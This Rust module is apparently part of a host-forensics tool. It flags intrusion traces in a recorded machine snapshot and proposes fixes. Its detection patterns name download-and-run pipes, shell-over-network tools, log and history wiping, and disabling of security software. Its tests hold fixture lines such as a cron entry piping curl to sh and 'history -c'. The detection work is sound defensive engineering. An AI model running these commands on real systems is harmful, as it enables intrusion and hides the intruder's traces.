//! Reads what an agent recorded about a machine, and points out what does not
//! belong. Plain code, so the same picture always gives the same answer.
use crate::brief::addresses_ai;
use crate::investigate::{is_shared, odd_place};
use crate::model::{is_external_ip, Entity, Level};
use crate::policy::Ask;
use crate::search::base_name;
use regex::{Regex, RegexSet};
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use std::collections::BTreeSet;
use std::sync::OnceLock;

const MAX_CLUES: usize = 200;
/// Of one kind. A build machine may have hundreds of programs in /tmp.
const MAX_EACH: usize = 15;

#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct Clue {
    pub level: Level,
    /// The part of the picture it comes from.
    pub part: String,
    pub text: String,
    /// Stays the same in a later picture, where the number of a process does not.
    pub id: String,
    /// What could be done about it.
    #[serde(default)]
    pub ask: Option<Fix>,
    /// Further measures, less urgent than the first.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub more: Vec<Fix>,
}
#[derive(Clone, Debug, Serialize, Deserialize)]
pub struct Fix {
    pub action: String,
    pub target: Entity,
    pub args: Value,
}
impl Fix {
    pub fn ask(&self, host: &str) -> Ask {
        Ask { step: step(&self.action, host, &self.args), action: self.action.clone(), target: self.target.clone(), hosts: vec![host.into()], args: self.args.clone(), minutes: 0 }
    }
}

/// The name of a step. The same measure always gets the same one, wherever the idea came from.
pub fn step(action: &str, host: &str, args: &Value) -> String {
    let what = match action {
        "stop_process" | "collect_memory" => format!("{}:{}", args["pid"], args["start"]),
        "disable_autorun" => text(args, "name").into(),
        _ => text(args, "path").into(),
    };
    format!("{action}:{}:{what}", host.to_lowercase())
}

pub fn stop(pid: i64, start: i64, image: &str) -> Fix {
    Fix { action: "stop_process".into(), target: Entity { kind: "process".into(), value: format!("{} ({pid})", image) }, args: json!({"pid": pid, "start": start, "image": image}) }
}
pub fn take_away(path: &str, sha256: &str) -> Fix {
    Fix { action: "quarantine_file".into(), target: Entity { kind: "file".into(), value: path.into() }, args: json!({"path": path, "sha256": sha256}) }
}
pub fn fetch_file(path: &str, sha256: &str) -> Fix {
    Fix { action: "collect_file".into(), ..take_away(path, sha256) }
}
pub fn copy_memory(pid: i64, start: i64, image: &str) -> Fix {
    Fix { action: "collect_memory".into(), ..stop(pid, start, image) }
}
pub fn no_autorun(name: &str, value: &str, was: &str) -> Fix {
    Fix { action: "disable_autorun".into(), target: Entity { kind: "autorun".into(), value: name.into() }, args: json!({"name": name, "value": value, "was": was}) }
}

fn text<'a>(v: &'a Value, k: &str) -> &'a str {
    v[k].as_str().unwrap_or("")
}
fn list<'a>(v: &'a Value, k: &str) -> &'a [Value] {
    v[k].as_array().map_or(&[], |a| a.as_slice())
}
pub fn short(s: &str) -> String {
    middle(&s.chars().map(|c| if c.is_control() { ' ' } else { c }).collect::<String>(), 300)
}
/// Leaves out the middle of a long text. What counts is often at the end, behind a long
/// row of harmless words.
pub fn middle(s: &str, max: usize) -> String {
    let n = s.chars().count();
    if n <= max {
        return s.into();
    }
    let front = max * 2 / 3;
    let (a, b): (String, String) = (s.chars().take(front).collect(), s.chars().skip(n - (max - front)).collect());
    format!("{a} […] {b}")
}
/// Two long names that differ somewhere stay two names.
fn name_of(id: &str) -> String {
    if id.chars().count() > 300 { format!("{} {}", short(id), &crate::model::sha256_hex(&[id])[..16]) } else { short(id) }
}

/// Commands that intruders type and administrators rarely do.
pub struct Tell {
    /// For the rule that raises an alert, so that people can silence one kind alone.
    pub id: &'static str,
    pub what: &'static str,
    pub level: Level,
}
pub fn tell(line: &str) -> Option<&'static Tell> {
    static RE: OnceLock<(RegexSet, Vec<Tell>)> = OnceLock::new();
    let (set, tells) = RE.get_or_init(|| {
        use Level::{High, Medium};
        let all = [
            (r"(?i)\b(curl|wget|fetch)(\.exe)?\b[^|;&]*\|\s*(sudo\s+(-\S+\s+)*)?(/\S*/)?(env\s+)?((ba|da|z|k)?sh|python[\d.]*|perl|php|ruby|node)\b|\b(ba|da|z|k)?sh\s+(-c\s+)?['\x22]*(<\(|\$\(|`)\s*(curl|wget)\b|\b(source|\.|eval)\s+['\x22]*(<\(|\$\()\s*(curl|wget)\b", "download-run", "runs something straight from the network", High),
            (r"/dev/(tcp|udp)/", "shell-connect", "opens a connection from the shell itself", High),
            (r"(?i)\b(nc|ncat|netcat|nc\.\w+|socat)(\.exe)?\b.*(\s-[a-z]*e\b|\s-c\b|--(sh-)?exec\b|exec:|system:)|\bmkfifo\b.*\b(nc|ncat|netcat|telnet|openssl)\b|\bsocket\b.*\b(dup2|pty\.spawn|subprocess)\b", "shell-over-network", "hands a shell to the network", High),
            (r"(?i)base64\s+(-d|-di|--decode|-D)\b.*\|\s*(sudo\s+)?(/\S*/)?((ba|da|z)?sh|python[\d.]*|perl)\b", "decode-run", "runs something that was hidden by encoding", High),
            (r"(?i)(\bhistory\s+-c|\bunset\s+HISTFILE|HISTFILE=/dev/null|HISTSIZE=0|\brm\s[^|;]*\.\w*_history|\bln\s[^|;]*/dev/null\s[^|;]*_history|\b(truncate|shred|unlink)\s[^|;]*\.\w*_history|\b(cp|cat)\s+/dev/null\s[^|;]*_history|\bclear-history|remove-item.*consolehost_history)", "hide-typing", "hides what was typed", High),
            (r"(?i)\b(rm|shred|truncate|unlink|srm)\s[^|;]*/var/log(/|\s|$)|>\s*/var/log/(auth|secure|syslog|messages|audit|wtmp|btmp|lastlog|kern|cron|journal)|\bwevtutil(\.exe)?\s+(cl|clear-log)\b|\bclear-eventlog|\bremove-eventlog|\bauditctl\s+(-D|-e\s*0)", "destroy-logs", "destroys logs", High),
            (r"(?i)\bjournalctl\s.*--(vacuum|rotate)", "shorten-logs", "removes older logs", Medium),
            (r"(?i)systemctl\s+(-\S+\s+)*(stop|disable|mask|kill)\s+(-\S+\s+)*(\S*auditd?|systemd-journald|rsyslog|syslog(-ng)?|cbdaemon|mdatp|nabasiem|wazuh|falcon|firewalld|ufw|apparmor|clamav|osquery|sysmon|crowdsec|fail2ban)|\bservice\s+(auditd|rsyslog|syslog(-ng)?|ufw|firewalld|cbdaemon|mdatp)\s+stop|\b(pkill|killall)\s[^|;]*\b(auditd|rsyslogd|syslog-ng|systemd-journal|nabasiem|falcon-sensor|wazuh-agentd|osqueryd|mdatp)|\bmdatp\s+config\s[^|;]*disabled|\baa-(teardown|disable|complain)\b|\bsetenforce\s+(0|permissive)|set-mppreference\s.*(-disable|-exclusion|maps\w*\s+0)|add-mppreference\s.*-exclusion|\bufw\s+(--force\s+)?(disable|reset)|\bip6?tables(-legacy|-nft)?\s+(-t\s+filter\s+)?(-F|--flush)(\s+(INPUT|OUTPUT|FORWARD))?\s*($|[;&|])|\bip6?tables(-legacy|-nft)?\s+(-P|--policy)\s+INPUT\s+ACCEPT|\bnft\s+flush\s+ruleset|netsh\s+advfirewall\s+set\s+\S+\s+state\s+off|\bsc(\.exe)?\s+(stop|delete|config)\s+(windefend|sense|sysmon|eventlog|nabasiem)|\bfltmc(\.exe)?\s+unload|\bauditpol(\.exe)?\s.*(/clear|/success:disable|/remove)", "protection-off", "switches protection off", High),
            (r"(?i)(>>?\s*|\btee\s+(-a\s+)?)\S*authorized_keys", "add-key", "lets a key sign in", High),
            (r"(?i)\bchmod\s+(\S+\s+)?([ugoa]*\+[rwx]*s|0?[467][0-7]{3})\s", "set-rights", "makes a program run with the rights of its owner", Medium),
            (r"(?i)\bchmod\s+\S*x?\s+/(tmp|var/tmp|dev/shm)/", "runnable-shared", "makes a file in a shared folder runnable", Medium),
            (r"(?i)\b(mimikatz|linpeas|winpeas|pspy(32|64)?|chisel|rubeus|sharphound|bloodhound|xmrig|cobalt\s?strike|meterpreter|lazagne|seatbelt\.exe|certify\.exe|secretsdump|impacket|psexec\.py|procdump(64)?(\.exe)?\s.*lsass|comsvcs(\.dll)?\b.*(minidump|#\+?24)|sekurlsa|amsiinitfailed|amsiutils)\b|\breg(\.exe)?\s+save\s+[\x22']?(hklm|hkey_local_machine)\\+(sam|system|security)\b", "attack-tool", "uses a well-known attack tool or method", High),
            (r"(?i)\b(powershell|pwsh)(\.exe)?\b.*\s[-/\u{2013}]e(c|n|nc|nco\w*)?\s+[\x22']?[A-Za-z0-9+/=]{40,}", "hidden-powershell", "runs hidden PowerShell", High),
            (r"(?i)(downloadstring|downloadfile|downloaddata|invoke-webrequest|invoke-restmethod|\biwr\b|\birm\b|net\.webclient).*\b(iex|invoke-expression)\b|\b(iex|invoke-expression)\b.*(downloadstring|downloaddata|invoke-webrequest|invoke-restmethod|\biwr\b|\birm\b|net\.webclient)|\bcertutil(\.exe)?\s.*[-/](urlcache|decode)\b|\bmshta(\.exe)?\s+[\x22']?(https?:|javascript:|vbscript:)|\bregsvr32(\.exe)?\s.*/i:https?:|\brundll32(\.exe)?\s.*javascript:|\bbitsadmin(\.exe)?\s.*/transfer\b", "download-run-windows", "fetches or runs something from the network in a way intruders like", High),
        ];
        (RegexSet::new(all.iter().map(|a| a.0)).expect("fixed patterns"), all.into_iter().map(|(_, id, what, level)| Tell { id, what, level }).collect())
    });
    set.matches(line).iter().map(|i| &tells[i]).rev().max_by_key(|t| t.level)
}
pub fn telling(line: &str) -> Option<&'static str> {
    tell(line).map(|t| t.what)
}

/// Number and start of each program that was running.
pub fn alive(v: &Value) -> Vec<(i64, i64)> {
    list(&v["parts"], "processes").iter().take(50_000).filter_map(|p| Some((p["pid"].as_i64()?, p["start"].as_i64()?))).collect()
}

/// A command that starts by itself and should not.
pub fn odd_start(value: &str) -> Option<&'static str> {
    static RE: OnceLock<Regex> = OnceLock::new();
    if let Some(t) = telling(value) {
        return Some(t);
    }
    RE.get_or_init(|| Regex::new(r"(?i)(^|[\s=\x22'@;|&(])(/tmp/|/var/tmp/|/dev/shm/|[a-z]:\\users\\public\\|[a-z]:\\windows\\temp\\|[a-z]:\\perflogs\\|\S*\\appdata\\local\\temp\\|%te?mp%|%public%|mshta\b|regsvr32\b.*http|rundll32\b.*javascript)").unwrap())
        .is_match(value).then_some("starts something from a folder that anyone can write to, or in a way that intruders like")
}

struct Reader {
    clues: Vec<Clue>,
}
impl Reader {
    fn add(&mut self, level: Level, part: &str, id: String, text: String, ask: Option<Fix>) {
        if self.clues.len() < MAX_CLUES && self.clues.iter().filter(|c| c.part == part && c.level == level).count() < MAX_EACH && !self.clues.iter().any(|c| c.id == id && c.ask.is_none() == ask.is_none()) {
            self.clues.push(Clue { level, part: part.into(), text: short(&text), id: name_of(&id), ask, more: vec![] });
        }
    }
}

/// Points out what stands out, worst first.
pub fn read(v: &Value) -> Vec<Clue> {
    let mut r = Reader { clues: vec![] };
    let p = &v["parts"];
    let win = v["system"] == "windows";
    let connections = list(p, "connections");
    for x in list(p, "processes") {
        let (image, cmd, pid, start) = (text(x, "image"), text(x, "cmdline"), x["pid"].as_i64().unwrap_or(0), x["start"].as_i64().unwrap_or(0));
        let out: BTreeSet<&str> = connections.iter().filter(|c| c["pid"] == pid && pid > 0 && c["state"] != "listening").map(|c| text(c, "remote")).filter(|ip| is_external_ip(ip) && *ip != "0.0.0.0" && *ip != "::").collect();
        let talks = if out.is_empty() { String::new() } else { format!(" It is connected to {}.", out.iter().take(3).copied().collect::<Vec<_>>().join(", ")) };
        let who = format!("{image} (process {pid}, as {})", text(x, "user"));
        let end = || Some(stop(pid, start, image));
        let deleted = x["deleted"] == true;
        let odd = odd_place(image);
        if x["hidden"] == true {
            r.add(Level::Critical, "processes", format!("hidden {image}"), format!("{who} hides from the list of programs. Something on this machine, perhaps in the kernel, covers for it.{talks}"), end());
        }
        if deleted && odd.is_some() {
            r.add(Level::High, "processes", format!("deleted {image}"), format!("{who} runs although its file was deleted.{talks}"), end());
        } else if let Some((level, what)) = odd {
            r.add(if out.is_empty() { level } else { Level::High }, "processes", format!("odd {image}"), format!("{who} {what}.{talks}"), end());
        } else if deleted {
            r.add(Level::Low, "processes", format!("old {image}"), format!("{who} still runs from a file that was deleted or replaced. That is usual after an update."), None);
        }
        if let Some(why) = telling(cmd) {
            r.add(Level::High, "processes", format!("command {cmd}"), format!("{who} {why}: {}.{talks}", short(cmd)), end());
        }
        let shell = ["sh", "bash", "dash", "zsh", "ash", "ksh", "busybox", "python3", "python", "perl", "ruby", "php", "nc", "ncat", "socat", "cmd.exe", "powershell.exe", "pwsh.exe"].iter().any(|s| base_name(image).eq_ignore_ascii_case(s) || (s.starts_with("py") && base_name(image).starts_with("python3.")));
        // "socket:[123]" may be a harmless local one. It counts when the network knows it.
        let inode = text(x, "socket_in_out").trim_start_matches("socket:[").trim_end_matches(']').parse::<u64>().ok();
        if let Some(c) = connections.iter().find(|c| inode.is_some() && c["inode"].as_u64() == inode && c["remote_port"].as_i64().unwrap_or(0) > 0) {
            r.add(if shell { Level::Critical } else { Level::Medium }, "processes", format!("remote {image}"), format!("{who} takes its input from {} and sends its output there. That is how someone far away uses a shell.", text(c, "remote")), end());
        }
        let loaded = list(x, "preload").iter().filter_map(Value::as_str).filter(|l| !l.starts_with("LD_LIBRARY_PATH="));
        // The variable can name several files. A harmless one must not hide the others.
        for file in loaded.flat_map(|l| l.split_once('=').map_or(l, |x| x.1).split([':', ' '])).filter(|f| !f.is_empty()).take(10) {
            let usual = !file.contains("/../") && ["/usr/lib", "/lib", "/snap/", "/opt/", "/usr/local/lib"].iter().any(|d| file.starts_with(d)) || !file.contains('/');
            r.add(if usual { Level::Low } else { Level::High }, "processes", format!("preload {image} {file}"), format!("{who} was started with foreign code from {file} loaded into it."), if usual { None } else { end() });
        }
        for l in list(x, "mapped").iter().filter_map(Value::as_str).filter(|l| !l.trim_end_matches(" (deleted)").ends_with(image) && odd.is_none()).take(3) {
            r.add(Level::Medium, "processes", format!("mapped {image} {l}"), format!("{who} runs code from {l}."), None);
        }
    }

    let k = &p["kernel"];
    for m in list(k, "hidden_modules").iter().filter_map(Value::as_str) {
        r.add(Level::Critical, "kernel", format!("module {m}"), format!("The kernel module {m} is loaded but missing from the list. It hides."), None);
    }
    let pattern = text(k, "core_pattern");
    if pattern.starts_with('|') && !["apport", "systemd-coredump", "abrt", "/bin/false", "/usr/bin/false", "/bin/true", "wsl-capture-crash"].iter().any(|u| pattern.contains(u)) {
        r.add(Level::High, "kernel", "core_pattern".into(), format!("The kernel starts {pattern} as root whenever a program crashes. A known way to stay or to leave a container."), None);
    }
    if !["", "/sbin/modprobe", "/usr/sbin/modprobe", "/bin/true", "/usr/bin/true"].contains(&text(k, "modprobe")) {
        r.add(Level::High, "kernel", "modprobe".into(), format!("The kernel uses {} to load modules, as root.", text(k, "modprobe")), None);
    }
    for l in list(k, "preload").iter().filter_map(Value::as_str).filter(|l| !l.trim().is_empty() && !l.starts_with('#')) {
        r.add(Level::High, "kernel", format!("ld.so.preload {l}"), format!("{l} is loaded into every program, through /etc/ld.so.preload."), None);
    }
    for m in list(p, "mounts").iter().filter_map(Value::as_str) {
        let at = m.split(' ').nth(1).unwrap_or("");
        if at.strip_prefix("/proc/").is_some_and(|d| d.split('/').next().is_some_and(|n| !n.is_empty() && n.bytes().all(|b| b.is_ascii_digit()))) {
            r.add(Level::High, "kernel", format!("mount {at}"), format!("Something is mounted over {at}, which hides a program."), None);
        }
    }

    for f in list(p, "temp_files") {
        let path = text(f, "path");
        let memory = path.starts_with("/dev/shm/");
        if text(f, "kind") == "program" || (memory && text(f, "kind") == "script") {
            r.add(if memory { Level::High } else { Level::Low }, "files", format!("file {path}"), format!("{path} is a program in a folder for temporary files."), Some(take_away(path, text(f, "sha256"))));
        }
    }
    for f in list(p, "changed_files") {
        let (path, mode) = (text(f, "path"), u32::from_str_radix(text(f, "mode"), 8).unwrap_or(0));
        let web = ["/var/www/", "/srv/", "/usr/share/nginx/", "/inetpub/wwwroot/"].iter().any(|d| path.replace('\\', "/").to_lowercase().contains(d));
        let name = path.rsplit(['/', '\\']).next().unwrap_or("");
        if mode & 0o4000 != 0 && gives_a_shell(name) {
            r.add(Level::Critical, "files", format!("setuid {path}"), format!("{path} runs with the rights of its owner, whoever starts it. With this program anyone on the machine gets all of them. Take the right away again: chmod u-s {path}"), None);
        } else if mode & 0o6000 != 0 && text(f, "package").is_empty() && !["/usr/bin/", "/usr/sbin/", "/usr/lib", "/usr/libexec/", "/bin/", "/sbin/", "/snap/", "/opt/google/", "/usr/local/", "/etc/", "/var/"].iter().any(|d| path.starts_with(d)) {
            r.add(Level::High, "files", format!("setuid {path}"), format!("{path} runs with the rights of its owner, whoever starts it, and lies in an unusual place."), Some(take_away(path, text(f, "sha256"))));
        } else if web && text(f, "kind") == "script" {
            r.add(Level::Medium, "files", format!("web {path}"), format!("{path} is a script on a website and changed since this began."), Some(take_away(path, text(f, "sha256"))));
        } else if name == "authorized_keys" {
            r.add(Level::Medium, "files", format!("keys {path}"), format!("{path}, which lists the keys that may sign in, changed since this began."), None);
        }
    }
    for (name, value) in p["autoruns"].as_object().into_iter().flatten() {
        let value = value.as_str().unwrap_or("");
        if let Some(why) = odd_start(value).filter(|_| !value.ends_with("(disabled)")) {
            // Something as large as a login script is better cleaned by a person.
            // In a file that everybody shares, only the odd lines go. The agent takes away what is not in `was`.
            let was = if is_shared(name) { value.lines().filter(|l| odd_start(l).is_none()).collect::<Vec<_>>().join("\n") } else { String::new() };
            let odd = value.lines().filter(|l| odd_start(l).is_some()).collect::<Vec<_>>().join("; ");
            let fix = (value.len() < 3900 && !value.starts_with("content ")).then(|| no_autorun(name, value, &was));
            r.add(Level::High, "autoruns", format!("autorun {name}"), format!("{name} {why}: {}", short(if odd.is_empty() { value } else { &odd })), fix);
        }
    }
    for h in list(p, "history") {
        let path = text(h, "path");
        if text(h, "link").ends_with("/dev/null") {
            r.add(Level::Medium, "history", format!("no history {path}"), format!("{path} leads to /dev/null, so nothing that is typed is kept."), None);
        }
        for l in list(h, "lines").iter().filter_map(Value::as_str) {
            if let Some(why) = telling(l) {
                r.add(Level::Medium, "history", format!("typed {l}"), format!("Typed in {path}: {}. This {why}.", short(l)), None);
            }
        }
    }
    for (name, s) in p["sign_ins"].as_object().into_iter().flatten() {
        if s["wiped"].as_i64().unwrap_or(0) > 0 {
            r.add(Level::High, "logs", format!("wiped {name}"), format!("{} record(s) of sign-ins in {name} were overwritten with zeros.", s["wiped"]), None);
        }
    }
    for l in list(p, "logs") {
        let path = text(l, "path");
        let main = ["auth.log", "secure", "syslog", "messages", "wtmp", "audit.log"].contains(&path.rsplit('/').next().unwrap_or(""));
        if main && (l["size"] == 0 || text(l, "link").ends_with("/dev/null")) {
            r.add(Level::Medium, "logs", format!("empty {path}"), format!("{path} is empty. Logs that matter rarely are."), None);
        }
    }
    if win {
        windows(p, &mut r);
    }
    // What people typed may well be a question to an AI. Elsewhere it has no place.
    for (part, x) in p.as_object().into_iter().flatten().filter(|(k, _)| *k != "history") {
        let hit = match x {
            Value::Array(a) => a.iter().any(|x| addresses_ai(&x.to_string())),
            Value::Object(o) => o.iter().any(|(k, x)| addresses_ai(&format!("{k} {x}"))),
            x => addresses_ai(&x.to_string()),
        };
        if hit {
            r.add(Level::High, part, format!("prompt {part}"), format!("Among the {} stands text that gives orders to an AI. Whoever wrote it expects one to read this.", part.replace('_', " ")), None);
        }
    }
    let mut c = r.clues;
    c.sort_by_key(|c| std::cmp::Reverse(c.level));
    c
}

fn windows(p: &Value, r: &mut Reader) {
    let w = &p["windows"];
    for f in list(w, "wmi_consumers") {
        let (name, what) = (text(f, "name"), text(f, "command"));
        // Ships with Windows.
        if name != "SCM Event Log Consumer" && name != "BVTConsumer" {
            r.add(Level::High, "autoruns", format!("wmi {name}"), format!("Windows itself starts something when an event happens (WMI consumer {name}): {}", short(what)), None);
        }
    }
    for (k, v) in w["defender"].as_object().into_iter().flatten() {
        if k.starts_with("Exclusion") {
            for x in v.as_array().into_iter().flatten().filter_map(Value::as_str) {
                let odd = odd_start(x).is_some() || x.len() <= 3 || x.to_lowercase().contains("\\temp") || x.to_lowercase().ends_with("\\programdata");
                r.add(if odd { Level::High } else { Level::Low }, "protection", format!("exclusion {x}"), format!("Defender does not look at {x}."), None);
            }
        } else if k.starts_with("Disable") && v == true {
            r.add(Level::High, "protection", format!("defender {k}"), format!("A part of Defender is switched off ({k})."), None);
        }
    }
    for j in list(w, "bits") {
        r.add(Level::Medium, "autoruns", format!("bits {}", text(j, "name")), format!("The download {} runs in the background: {}", text(j, "name"), short(text(j, "files"))), None);
    }
}

/// Programs that start others or write any file. No system gives them the rights of their owner.
pub fn gives_a_shell(name: &str) -> bool {
    let plain = name.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    ["bash", "sh", "dash", "ash", "zsh", "ksh", "fish", "busybox", "python", "perl", "ruby", "php", "node", "lua", "find", "vi", "vim", "nano", "ed", "cp", "mv", "tar", "awk", "gawk", "mawk", "sed", "env", "less", "more", "tee", "dd", "nmap", "gdb", "make", "xargs", "nohup", "time", "timeout", "openssl", "curl", "wget", "rsync", "socat", "nc", "cmd", "powershell", "pwsh", "wscript", "cscript", "mshta", "rundll32", "regsvr32", "certutil", "bitsadmin"].contains(&plain)
}

#[derive(Debug, Serialize)]
pub struct Difference<'a> {
    pub gone: Vec<&'a Clue>,
    pub still: Vec<&'a Clue>,
    pub new: Vec<&'a Clue>,
    /// No longer seen, but the part it belongs to was not read in full this time.
    pub unsure: Vec<&'a Clue>,
}
/// What changed between two pictures of the same machine. Shows whether cleaning up worked.
/// `unread` tells which parts are missing in the last one.
pub fn compare<'a>(first: &'a [Clue], last: &'a [Clue], unread: impl Fn(&str) -> bool) -> Difference<'a> {
    let matters = |c: &&Clue| c.level >= Level::Medium && c.part != "history";
    let has = |all: &[Clue], c: &Clue| all.iter().any(|x| x.id == c.id);
    let (unsure, gone) = first.iter().filter(matters).filter(|c| !has(last, c)).partition(|c| unread(&c.part));
    Difference {
        gone, unsure,
        still: last.iter().filter(matters).filter(|c| has(first, c)).collect(),
        new: last.iter().filter(matters).filter(|c| !has(first, c)).collect(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn picture() -> Value {
        json!({"system": "linux", "parts": {
            "processes": [
                {"pid": 1, "start": 1, "image": "/usr/lib/systemd/systemd", "cmdline": "/sbin/init", "user": "root"},
                {"pid": 10, "start": 5, "image": "/usr/sbin/sshd", "cmdline": "sshd", "user": "root", "deleted": true},
                {"pid": 11, "start": 5, "image": "/tmp/.x", "cmdline": "/tmp/.x", "user": "www-data", "deleted": true},
                {"pid": 12, "start": 6, "image": "/usr/bin/bash", "cmdline": "bash -i", "user": "www-data", "socket_in_out": "socket:[77]"},
                {"pid": 13, "start": 6, "image": "/usr/bin/bash", "cmdline": "bash", "user": "ann", "socket_in_out": "socket:[78]"},
                {"pid": 14, "start": 6, "image": "/usr/bin/kworkerds", "cmdline": "x", "user": "root", "hidden": true},
                {"pid": 15, "start": 6, "image": "/usr/bin/firefox", "cmdline": "firefox", "user": "ann", "preload": ["LD_PRELOAD=/snap/firefox/x.so", "LD_PRELOAD=:/snap/helper/403/usr/$LIB/bindtextdomain.so"]},
                {"pid": 16, "start": 6, "image": "/usr/bin/less", "cmdline": "less", "user": "ann", "preload": ["LD_PRELOAD=/usr/lib/a.so:/dev/shm/b.so"]}],
            "connections": [
                {"pid": 11, "remote": "198.51.100.7", "remote_port": 4444, "state": "connected", "inode": 5},
                {"pid": 12, "remote": "198.51.100.7", "remote_port": 4445, "state": "connected", "inode": 77}],
            "kernel": {"core_pattern": "|/usr/share/apport/apport -p%p", "modprobe": "/sbin/modprobe", "hidden_modules": ["diamorphine"], "preload": []},
            "mounts": ["proc /proc proc rw 0 0", "tmpfs /proc/14 tmpfs rw 0 0", "x /proc/sys/fs/binfmt_misc x rw 0 0"],
            "temp_files": [{"path": "/dev/shm/a", "kind": "program", "sha256": "aa"}, {"path": "/tmp/notes.txt"}],
            "changed_files": [{"path": "/usr/bin/sudo", "mode": "4755"}, {"path": "/home/x/.s", "mode": "4755", "sha256": "bb"}, {"path": "/usr/bin/python3.12", "mode": "4755"}, {"path": "/opt/web/sandbox", "mode": "4755", "package": "web-browser"}, {"path": "/var/www/html/a.php", "kind": "script", "mode": "0644"}],
            "autoruns": {"/etc/cron.d/x": "* * * * * root /tmp/.x", "/etc/cron.d/e2scrub_all": "30 3 * * 0 root test -e /run/systemd/system", "/etc/cron.d/y": "@reboot root curl http://x/a | sh"},
            "history": [{"path": "/root/.bash_history", "lines": ["ls", "curl http://x/a|sh", "history -c", "chmod +x /tmp/.x", "curl https://example.com -o a"]}, {"path": "/home/x/.bash_history", "link": "/dev/null"}],
            "sign_ins": {"wtmp": {"wiped": 2}, "btmp": {"wiped": 0}},
            "logs": [{"path": "/var/log/auth.log", "size": 0}, {"path": "/var/log/boot.log", "size": 0}]
        }})
    }

    #[test]
    fn only_the_odd_line_of_a_shared_file_is_to_go() {
        let all = "0 2 * * * run-parts /etc/periodic/daily\n* * * * * /tmp/.x/a";
        let c = read(&json!({"system": "linux", "parts": {"autoruns": {"/etc/crontabs/root": all, "/etc/cron.d/x": all}}}));
        let get = |id: &str| c.iter().find(|c| c.id == id).unwrap();
        let shared = get("autorun /etc/crontabs/root");
        assert!(shared.text.ends_with(": * * * * * /tmp/.x/a"), "{}", shared.text);
        assert_eq!(shared.ask.as_ref().unwrap().args["was"], "0 2 * * * run-parts /etc/periodic/daily");
        assert_eq!(get("autorun /etc/cron.d/x").ask.as_ref().unwrap().args["was"], "");
    }

    #[test]
    fn what_an_intruder_leaves_stands_out_and_the_rest_does_not() {
        let c = read(&picture());
        let all: Vec<String> = c.iter().map(|c| format!("{} {}", c.level.as_str(), c.text)).collect();
        let has = |a: &str, b: &str| all.iter().any(|t| t.starts_with(a) && t.contains(b));
        for (level, part) in [("high", "/tmp/.x (process 11, as www-data) runs although its file was deleted. It is connected to 198.51.100.7"), ("critical", "takes its input from 198.51.100.7"), ("critical", "hides from the list"),
            ("critical", "diamorphine"), ("high", "/proc/14"), ("high", "/dev/shm/a"), ("high", "/home/x/.s"), ("high", "/dev/shm/b.so loaded into it"), ("critical", "chmod u-s /usr/bin/python3.12"), ("medium", "a.php"), ("high", "/etc/cron.d/x starts something"), ("high", "/etc/cron.d/y runs something straight"),
            ("medium", "history -c. This hides"), ("medium", "/dev/null"), ("high", "2 record(s)"), ("medium", "auth.log is empty"), ("low", "usual after an update")] {
            assert!(has(level, part), "missing {level} '{part}' in {all:#?}");
        }
        for no in ["high", "medium"] {
            assert!(!has(no, "bindtextdomain"), "{all:#?}");
        }
        for no in ["process 13", "/opt/web/sandbox", "/usr/bin/sudo", "e2scrub", "binfmt", "core_pattern", "notes.txt", "example.com", "boot.log", "systemd (process 1,"] {
            assert!(!all.iter().any(|t| t.contains(no)), "{no} is harmless: {all:#?}");
        }
        assert!(c.is_sorted_by_key(|c| std::cmp::Reverse(c.level)));
        let fix = c.iter().find(|c| c.text.contains("/etc/cron.d/x ")).unwrap().ask.clone().unwrap().ask("Web01");
        assert_eq!((fix.step.as_str(), fix.args["value"].as_str()), ("disable_autorun:web01:/etc/cron.d/x", Some("* * * * * root /tmp/.x")));
    }

    #[test]
    fn a_second_picture_shows_what_is_left() {
        let (a, mut v) = (read(&picture()), picture());
        v["parts"]["processes"].as_array_mut().unwrap().retain(|p| p["pid"] != 11);
        v["parts"]["temp_files"] = json!([{"path": "/dev/shm/b", "kind": "program"}]);
        let b = read(&v);
        let d = compare(&a, &b, |_| false);
        let t = |v: &[&Clue]| v.iter().map(|c| c.text.clone()).collect::<String>();
        assert!(t(&d.gone).contains("process 11") && t(&d.gone).contains("/dev/shm/a") && t(&d.new).contains("/dev/shm/b") && t(&d.still).contains("diamorphine"));
        assert!(read(&json!({})).is_empty() && read(&json!({"system": "windows", "parts": {"processes": "junk", "autoruns": []}})).is_empty(), "odd input does no harm");
    }

    #[test]
    fn a_long_command_cannot_hide_its_end() {
        let long = format!("echo {} ; curl http://x.example/p", "a ".repeat(5_000));
        let s = short(&long);
        assert!(s.starts_with("echo a") && s.ends_with("curl http://x.example/p") && s.chars().count() < 320, "{s}");
        let other = long.replacen("a a a", "a b a", 1).replace("a a a a", "a a a é");
        assert!(short(&long).len() < 400 && name_of(&long) != name_of(&other) && name_of("a\nb") == "a b");
    }
}
